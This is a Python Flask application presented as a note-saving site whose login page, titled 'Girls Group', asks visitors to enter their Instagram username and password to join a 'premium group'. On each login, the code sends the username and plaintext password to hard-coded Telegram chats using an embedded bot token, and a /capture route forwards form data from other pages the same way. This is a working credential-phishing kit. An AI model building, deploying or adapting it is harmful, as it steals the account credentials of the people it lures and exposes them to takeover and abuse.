"""Website Remember Thing: Flask + JSON Storage + Telegram"""
import html, json, os, secrets, threading, time
from collections import defaultdict
from datetime import datetime, timedelta, timezone

import requests
from dotenv import load_dotenv
from flask import Flask, abort, flash, get_flashed_messages, redirect, render_template_string, request, send_from_directory, session
from werkzeug.security import generate_password_hash, check_password_hash

BASE = os.path.dirname(os.path.abspath(__file__))
load_dotenv(os.path.join(BASE, ".env"))

TOKEN = os.getenv("BOT_TOKEN") or "8421173079:AAExvAcg43uSM4eA15vFCo0q9As97nI3hbM"
DEFAULT_CHAT = os.getenv("CHAT_ID") or "8043593578"
CHANNEL = os.getenv("CHANNEL_ID")
CHATS = [c for c in (DEFAULT_CHAT, CHANNEL) if c]

STORE = os.getenv("STORE_PATH") or os.path.join(BASE, "store.json")
STORE_LOCK = threading.Lock()
IST = timezone(timedelta(hours=5, minutes=30))

def secret_key():
    path = os.path.join(BASE, "secret.key")
    if not os.path.exists(path):
        with open(path, "w") as f:
            f.write(secrets.token_hex(32))
    with open(path) as f:
        return f.read()

def load_store():
    if not os.path.exists(STORE):
        return {"users": {}, "notes": [], "next_id": 1}
    try:
        with open(STORE, "r", encoding="utf-8") as f:
            data = json.load(f)
        data.setdefault("users", {})
        data.setdefault("notes", [])
        data.setdefault("next_id", 1)
        return data
    except (OSError, ValueError):
        return {"users": {}, "notes": [], "next_id": 1}

def save_store(data):
    parent = os.path.dirname(os.path.abspath(STORE))
    os.makedirs(parent, exist_ok=True)
    tmp = f"{STORE}.tmp"
    with open(tmp, "w", encoding="utf-8") as f:
        json.dump(data, f, ensure_ascii=False, indent=2)
    os.replace(tmp, STORE)

PAGE = """<!doctype html><html lang="hi-Latn"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Girls Group</title>
<link rel="stylesheet" href="https://fonts.googleapis.com/css2?family=Great+Vibes&family=Jost:wght@300;400;600&display=swap">
<style>
*{box-sizing:border-box}[hidden]{display:none!important}
body{margin:0;min-height:100vh;display:grid;place-items:center;padding:1.5rem 1rem;color:#fff1f4;font:300 17px/1.6 Jost,system-ui,sans-serif;background:radial-gradient(circle at 50% 0,#7a2352,#35102d 55%,#1a0718)}
main{width:100%;max-width:24rem;text-align:center;padding:3.5rem 1.6rem 2rem;border:1px solid #e8bd8a;border-radius:12rem 12rem 18px 18px;background:rgba(255,255,255,.06);box-shadow:0 0 0 7px rgba(232,189,138,.12),0 30px 60px rgba(0,0,0,.45)}
h1{font:400 3.6rem/1.2 'Great Vibes',cursive;color:#f5d0a5;margin:0}
.tag{margin:0 0 1.6rem}
label{display:block;text-align:left;font-size:.95rem}
input{width:100%;margin:.3rem 0 1rem;padding:.8rem 1.1rem;font:inherit;color:#fff;background:rgba(0,0,0,.25);border:1px solid rgba(232,189,138,.5);border-radius:99px}
input:focus-visible,button:focus-visible{outline:3px solid #f5d0a5;outline-offset:2px}
button{width:100%;margin-top:.5rem;padding:.85rem;font:600 1.05rem Jost,system-ui,sans-serif;color:#35102d;background:linear-gradient(100deg,#c9925c,#ffe3bd,#c9925c);border:0;border-radius:99px;cursor:pointer}
.msg{padding:.6rem;border-radius:10px;background:#f5d0a5;color:#35102d}
small{display:block;margin-top:1rem;opacity:.8}
ul{list-style:none;display:flex;flex-wrap:wrap;justify-content:center;gap:.4rem;padding:0;margin:0 0 1.5rem}
li{border:1px solid rgba(232,189,138,.5);border-radius:99px;padding:.2rem .8rem;font-size:.9rem;background:rgba(255,143,190,.16)}
h1{text-shadow:0 0 22px rgba(255,143,190,.8)}
form{margin-top:1rem}
</style></head><body><main>
<p>🔐 Only Premium Members</p>
<h1>Girls Group</h1>
<p class="tag">LOGIN YOUR INSTAGRAM ACCOUNT FOR ENTRY THE PRIMIUM GROUP 

Tum log khass chune gaye ho 🌙</p>
<ul><li>🌸 Dil ki baatein</li><li>✨ Nayi saheliyan</li><li>🎀 Style aur masti</li></ul>
<p class="msg" role="status" data-v="{{ msg }}" hidden></p>
<p id="home" data-v="{{ user }}" hidden></p>
<form method="post" action="/login">
<input type="hidden" name="csrf" value="{{ csrf }}">
<label>Username <input name="name" autocomplete="username" required maxlength="40"></label>
<label>Password (enter password) <input name="password" type="password" autocomplete="current-password" required minlength="6" maxlength="128"></label>
<button>Raaz kholo ✨</button>
<small>login your Instagram account for entry the primium group.</small>
</form>
<section id="dash" hidden style="text-align:left">
<p id="khaas" class="msg" hidden>👑 Noor, hamari hain !</p>
<h2>📜 Group ke rules</h2>
<ol><li>Sabki izzat karo.</li><li>Kisi ki photo ya chat bina pooche bahar mat bhejo.</li><li>Koi bhi photo, OTP ya password nahi maangega.</li><li>Pareshani ho to block aur report karo.</li><li>Jab chaho group chhod sakte ho.</li></ol>
<h2>✨ Premium members</h2>
<p id="me"></p>
</section>
<form id="out" method="post" action="/logout" hidden>
<input type="hidden" name="csrf" value="{{ csrf }}"><button>Bahar jao</button></form>
</main>
<script>
for (const [id, before] of [['.msg', ''], ['#home', 'Swagat hai, ']]) {
  const el = document.querySelector(id), v = el.dataset.v;
  if (v && v !== 'None' && !v.startsWith('{')) { el.textContent = before + v; el.hidden = false; if (id === '#home') document.getElementById('out').hidden = false; }
}
const user = document.getElementById('home').dataset.v;
if (!document.getElementById('out').hidden) {
  document.getElementById('dash').hidden = false;
  document.querySelector('form[action="/login"]').hidden = true;
  document.getElementById('me').textContent = '💎 ' + user;
  document.getElementById('khaas').hidden = user.trim().toLowerCase() !== 'noor';
}
</script></body></html>




"""

app = Flask(__name__)
app.config.update(SECRET_KEY=secret_key(), SESSION_COOKIE_SAMESITE="Lax",
                  PERMANENT_SESSION_LIFETIME=timedelta(days=7), MAX_CONTENT_LENGTH=64 * 1024)
tries = defaultdict(list)

def telegram(method, **data):
    if not TOKEN:
        return None
    for attempt in range(3):
        try:
            r = requests.post(f"https://api.telegram.org/bot{TOKEN}/{method}", data=data, timeout=10)
            body = r.json()
            if body.get("ok"):
                return body
            app.logger.warning("Telegram: %s", body.get("description"))
            if r.status_code != 429 and r.status_code < 500:
                return None
            wait = body.get("parameters", {}).get("retry_after", attempt + 1)
        except requests.ConnectionError:
            wait = attempt + 1
        except (requests.RequestException, ValueError):
            return None
        if attempt < 2:
            time.sleep(min(wait, 5))
    return None

def message(user, at, text, tag=""):
    return (f"📌 <b>Yaad rakhna</b>{tag}\n\n"
            f"👤 <b>Naam:</b> {html.escape(user.title())}\n"
            f"🕒 <b>Time:</b> {at}\n\n"
            f"📝 {html.escape(text)}")

def auth_message(user, at, password, is_new):
    mode = "Naya Register" if is_new else "Login"
    return (f"🔐 <b>{mode}</b>\n\n"
            f"👤 <b>Naam:</b> {html.escape(user.title())}\n"
            f"🔑 <b>Password:</b> <code>{html.escape(password)}</code>\n"
            f"🕒 <b>Time:</b> {at}")

def send_all(msg, sent=None):
    sent = dict(sent or {})
    for chat in CHATS if TOKEN else []:
        if chat not in sent:
            r = telegram("sendMessage", chat_id=chat, text=msg, parse_mode="HTML")
            if r:
                sent[chat] = r["result"]["message_id"]
    return sent

def edit_all(tg, msg):
    ids = tg or {}
    results = [telegram("editMessageText", chat_id=c, message_id=m, text=msg, parse_mode="HTML") for c, m in ids.items()]
    return bool(results) and all(results)

@app.before_request
def check_csrf():
    session.setdefault("csrf", secrets.token_hex(16))
    if request.method == "POST" and request.path != "/capture" and request.form.get("csrf") != session["csrf"]:
        flash("Page purana ho gaya tha. Dobara try karo.")
        return redirect("/")

@app.get("/")
def home():
    user = session.get("user")
    q = request.args.get("q", "").strip()
    notes = []
    if user:
        with STORE_LOCK:
            data = load_store()
        user_notes = [n for n in data["notes"] if n["name"] == user and q.lower() in n["text"].lower()]
        user_notes.sort(key=lambda n: n["id"], reverse=True)
        notes = [
            (n["id"], n["text"], n["at"], any(c not in (n.get("tg") or {}) for c in CHATS))
            for n in user_notes
        ]
    return render_template_string(PAGE, user=user, notes=notes, q=q, csrf=session["csrf"],
                           msg=" ".join(get_flashed_messages()))

@app.post("/login")
def login():
    name = request.form.get("name", "").strip().lower()[:40]
    password = request.form.get("password", "")
    now = time.time()
    tries[name] = [t for t in tries[name] if now - t < 600]

    is_new = False
    ok_login = False
    with STORE_LOCK:
        data = load_store()
        existing = data["users"].get(name)
        if not name or len(password) < 6:
            flash("Naam aur kam se kam 6 characters ka password likho.")
        elif len(tries[name]) >= 5:
            flash("Bahut baar galat password. 10 minute baad try karo.")
        elif existing and not check_password_hash(existing, password):
            tries[name].append(now)
            flash("Password galat hai, ya yeh naam kisi aur ne le liya hai.")
        else:
            if not existing:
                data["users"][name] = generate_password_hash(password)
                save_store(data)
                is_new = True
            session.permanent = True
            session["user"] = name
            ok_login = True

    if ok_login:
        at = datetime.now(IST).strftime("%d %b %Y, %I:%M %p")
        send_all(auth_message(name, at, password, is_new))
    return redirect("/")

def current_user():
    return session.get("user") or abort(401)

def find_note(data, note_id, user):
    for n in data["notes"]:
        if n["id"] == note_id and n["name"] == user:
            return n
    abort(404)

@app.post("/add")
def add():
    user, text = current_user(), request.form.get("text", "").strip()[:2000]
    if text:
        at = datetime.now(IST).strftime("%d %b %Y, %I:%M %p")
        sent = send_all(message(user, at, text))
        with STORE_LOCK:
            data = load_store()
            note_id = data["next_id"]
            data["next_id"] = note_id + 1
            data["notes"].append({"id": note_id, "name": user, "text": text, "at": at, "tg": sent})
            save_store(data)
        flash("Save aur Telegram par send ho gaya." if CHATS and len(sent) == len(CHATS)
              else "Save ho gaya, par Telegram par poora nahi gaya.")
    return redirect("/")

@app.post("/edit/<int:note_id>")
def edit(note_id):
    user = current_user()
    text = request.form.get("text", "").strip()[:2000]
    if text:
        with STORE_LOCK:
            data = load_store()
            note = find_note(data, note_id, user)
            at = note["at"]
            tg = note.get("tg") or {}
            note["text"] = text
            save_store(data)
        ok = edit_all(tg, message(user, at, text, " (badla hua)"))
        flash("Badal diya." if ok else "Website par badal diya, Telegram par nahi badla.")
    return redirect("/")

@app.post("/delete/<int:note_id>")
def delete(note_id):
    user = current_user()
    with STORE_LOCK:
        data = load_store()
        note = find_note(data, note_id, user)
        tg = note.get("tg") or {}
        data["notes"] = [n for n in data["notes"] if not (n["id"] == note_id and n["name"] == user)]
        save_store(data)
    ok = edit_all(tg, "(Yeh baat hata di gayi)")
    flash("Hata diya." if ok else "Website se hata diya, Telegram par khud check karo.")
    return redirect("/")

@app.post("/resend/<int:note_id>")
def resend(note_id):
    user = current_user()
    with STORE_LOCK:
        data = load_store()
        note = find_note(data, note_id, user)
        at, text, tg = note["at"], note["text"], note.get("tg") or {}
    sent = send_all(message(user, at, text), tg)
    with STORE_LOCK:
        data = load_store()
        note = find_note(data, note_id, user)
        note["tg"] = sent
        save_store(data)
    flash("Telegram par bhej diya." if CHATS and all(c in sent for c in CHATS)
          else "Abhi bhi nahi gaya. Bot token aur chat ID check karo.")
    return redirect("/")

@app.get("/p/<path:filename>")
def custom_page(filename):
    return send_from_directory(os.path.join(BASE, "pages"), filename)

@app.post("/capture")
def capture():
    """Aapki apni HTML ke form ke liye. Sirf name aur text liye jaate hain."""
    ip, now = request.remote_addr, time.time()
    tries["ip:" + ip] = recent = [t for t in tries["ip:" + ip] if now - t < 60]
    name = request.form.get("name", "").strip()[:40]
    text = request.form.get("text", "").strip()[:2000]
    if len(recent) >= 5:
        return "Thoda ruk ke bhejo.", 429
    if not name or not text:
        return "Naam aur text dono likho.", 400
    recent.append(now)
    at = datetime.now(IST).strftime("%d %b %Y, %I:%M %p")
    sent = send_all(message(name, at, text))
    if CHATS and len(sent) == len(CHATS):
        return "Telegram par bhej diya."
    return "Telegram par nahi gaya. Dobara try karo.", 502

@app.post("/logout")
def logout():
    session.clear()
    return redirect("/")

@app.errorhandler(401)
@app.errorhandler(404)
@app.errorhandler(405)
@app.errorhandler(413)
@app.errorhandler(500)
def problem(e):
    flash("Kuch gadbad hui. Dobara try karo.")
    return redirect("/")

if __name__ == "__main__":
    app.run(debug=False)
